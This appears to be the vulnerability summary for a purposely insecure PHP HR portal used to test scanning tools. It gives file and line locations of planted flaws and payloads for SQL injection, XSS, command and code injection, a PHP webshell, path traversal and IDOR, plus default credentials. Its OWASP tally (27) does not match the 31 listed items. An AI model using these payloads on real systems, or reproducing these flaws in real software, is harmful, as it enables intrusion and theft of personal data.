# HR Portal — Vulnerability Summary

> Vulnerable web app สำหรับทดสอบ VA Tools / POC  
> Stack: PHP 7.4 + Apache + MySQL 8.0 | Port: **8888**

---

## 1. Injection

| # | ช่องโหว่ | ไฟล์ | ตำแหน่ง / Payload |
|---|---------|------|-------------------|
| 1 | **SQL Injection — Login** | `public/login.php` | บรรทัด 32 — `"SELECT * FROM users WHERE username = '$username'"` |
| 2 | **SQL Injection — Search** | `public/search.php` | บรรทัด 23–28 — `WHERE full_name LIKE '%$q%'` |
| 3 | **SQL Injection — Profile** | `public/profile.php` | บรรทัด 22–25 — `WHERE e.id = $id` |
| 4 | **SQL Injection — Update Profile** | `public/profile.php` | บรรทัด 45 — `UPDATE employees SET phone='$phone'` |
| 5 | **Reflected XSS** | `public/search.php` | บรรทัด 55, 66 — `echo $q` โดยไม่มี `htmlspecialchars()` |
| 6 | **Stored XSS** | `public/admin/comments.php` | บรรทัด 116 — `echo $c['content']` ไม่ escape |
| 7 | **Command Injection** | `public/ping.php` | บรรทัด 25–26 — `shell_exec("ping -c 4 " . $host)` |
| 8 | **Code Injection (eval/SSTI)** | `public/admin/index.php` | บรรทัด 31 — `eval("\$report_output = \"$report_name\";")` |

**Payload ตัวอย่าง:**
```
# SQLi Login bypass
Username: admin' OR '1'='1'--

# SQLi UNION dump users
/search.php?q=' UNION SELECT 1,username,password,email,role,department,salary,phone,address,national_id,hire_date FROM users--

# XSS
/search.php?q=<script>alert(document.cookie)</script>

# Command Injection
/ping.php?host=127.0.0.1; cat /etc/passwd

# Code Injection
POST /admin/  →  report_name="; system('id'); //
```

---

## 2. Broken Authentication & Session

| # | ช่องโหว่ | ไฟล์ | ตำแหน่ง |
|---|---------|------|---------|
| 9 | **Username Enumeration** | `public/login.php` | บรรทัด 57–63 — error message ต่างกัน ("User not found" vs "Invalid password") |
| 10 | **No Rate Limit / No Lockout** | `public/login.php` | ไม่มี counter หรือ delay ใดๆ ก่อน query |
| 11 | **Session Fixation** | `public/login.php` | บรรทัด 41 — ไม่มีการเรียก `session_regenerate_id(true)` หลัง login |
| 12 | **Remember Me — Plain Text Cookie** | `public/login.php` | บรรทัด 49–51 — `setcookie('remember_password', $user['password'], ...)` |
| 13 | **No CSRF Token** | ทุก form ในระบบ | ไม่มี token ใดๆ ใน login, profile, upload, comments, admin |

**วิธีทดสอบ Session Fixation:**
```
1. บันทึก PHPSESSID ก่อน login
2. Login ด้วย admin / admin123
3. ตรวจสอบว่า PHPSESSID ยังเหมือนเดิม (ไม่ถูก regenerate)
```

---

## 3. Sensitive Data Exposure

| # | ช่องโหว่ | URL / ไฟล์ | รายละเอียด |
|---|---------|-----------|-----------|
| 14 | **Plain Text Passwords in DB** | `init.sql` บรรทัด 65–75 | รหัสผ่านทุก user เก็บแบบ plain text ไม่มี hash |
| 15 | **Hardcoded Credentials** | `config.php` บรรทัด 9–19 | `DB_PASS`, `ADMIN_PASS`, `SECRET_KEY` อยู่ใน code |
| 16 | **Exposed .env File** | `http://localhost:8888/.env` | DB creds, AWS keys, SMTP password |
| 17 | **Exposed DB Backup** | `http://localhost:8888/backup/backup.sql` | Full dump พร้อม plain text passwords ทุก user |
| 18 | **Source Code Disclosure** | `http://localhost:8888/config.php` | ไฟล์ config เข้าถึงได้จาก browser โดยตรง |

**ข้อมูลที่รั่วใน .env:**
```
DB_PASSWORD=hrpass123
ADMIN_PASSWORD=admin123
SECRET_KEY=s3cr3t_k3y_2024_hr_portal
AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE
AWS_SECRET_ACCESS_KEY=wJalrXUtnFEMI/K7MDENG/...
SMTP_PASS=SmtpP@ss2024!
```

---

## 4. Broken Access Control

| # | ช่องโหว่ | URL | รายละเอียด |
|---|---------|-----|-----------|
| 19 | **IDOR — Employee Profile** | `/profile.php?id=1` ถึง `?id=10` | ไม่ check ว่า id นั้นเป็นของ user ที่ login อยู่ — เห็น salary, national ID, address |
| 20 | **Admin — No Auth Check** | `/admin/` | ไม่มี session check เลย เข้าได้โดยไม่ login |
| 21 | **Forceful Browsing** | `/admin/users.php`, `/admin/logs.php`, `/admin/comments.php` | ทุกหน้า admin เข้าได้โดยตรง |
| 22 | **Parameter Tampering** | `/profile.php?id=1&role=admin` | `$_GET['role']` เขียนทับ `$_SESSION['role']` ได้ทันที |

**Payload IDOR:**
```
# ดู salary + national ID ของทุก employee
/profile.php?id=1   → admin (150,000 บาท)
/profile.php?id=5   → Alice Johnson (120,000 บาท)

# Role escalation
/profile.php?id=1&role=admin
```

---

## 5. Security Misconfiguration

| # | ช่องโหว่ | ไฟล์ / URL | รายละเอียด |
|---|---------|-----------|-----------|
| 23 | **PHP display_errors = On** | `Dockerfile` บรรทัด 14 | stack trace และ error details แสดงในทุกหน้า |
| 24 | **Missing Security Headers** | `public/includes/header.php` บรรทัด 7–10 | ไม่มี CSP, X-Frame-Options, HSTS, X-Content-Type-Options |
| 25 | **PHP Version Exposed** | HTTP Header `X-Powered-By` | `Dockerfile` บรรทัด 16 — `expose_php = On` |
| 26 | **Directory Listing — /uploads/** | `http://localhost:8888/uploads/` | Apache `Options Indexes` เปิดอยู่ (`Dockerfile` บรรทัด 22) |
| 27 | **robots.txt Path Disclosure** | `http://localhost:8888/robots.txt` | เปิดเผย `/admin/`, `/backup/`, `/.env`, `/config.php` |
| 28 | **PHP Info Disclosure** | `http://localhost:8888/phpinfo.php` | `public/phpinfo.php` — `phpinfo()` เปิดให้ทุกคนเข้าถึง |

---

## 6. File & Path Vulnerabilities

| # | ช่องโหว่ | ไฟล์ | ตำแหน่ง / Payload |
|---|---------|------|-------------------|
| 29 | **Unrestricted File Upload** | `public/upload.php` | บรรทัด 17–40 — ไม่ validate type, ext, MIME |
| 30 | **Webshell Execution** | `http://localhost:8888/uploads/shell.php` | Apache execute PHP ใน `/uploads/` (`Dockerfile` บรรทัด 27) |
| 31 | **Path Traversal** | `public/download.php` | บรรทัด 23, 36 — `file_get_contents('/var/www/html/' . $file)` |

**Payload:**
```bash
# Upload webshell
echo '<?php system($_GET["cmd"]); ?>' > shell.php
# Upload via /upload.php
# Execute:
curl "http://localhost:8888/uploads/shell.php?cmd=id"
curl "http://localhost:8888/uploads/shell.php?cmd=cat+/etc/passwd"

# Path Traversal
/download.php?file=../../../etc/passwd
/download.php?file=../.env
/download.php?file=../backup/backup.sql
```

---

## สรุปจำนวนช่องโหว่ตาม OWASP Top 10 (2021)

| OWASP Category | จำนวน |
|----------------|-------|
| A01 — Broken Access Control | 5 |
| A02 — Cryptographic Failures | 1 |
| A03 — Injection | 8 |
| A04 — Insecure Design | 2 |
| A05 — Security Misconfiguration | 6 |
| A07 — Identification & Auth Failures | 5 |
| **รวม** | **27** |

---

## Credentials เริ่มต้น

| Username | Password | Role |
|----------|----------|------|
| admin | admin123 | admin |
| john.doe | password123 | employee |
| alice.johnson | alice456 | manager |
| grace.taylor | grace@hr | hr |

> ทุก password เก็บแบบ plain text ใน DB — ดูได้ที่ `/admin/users.php` หรือ `/backup/backup.sql`
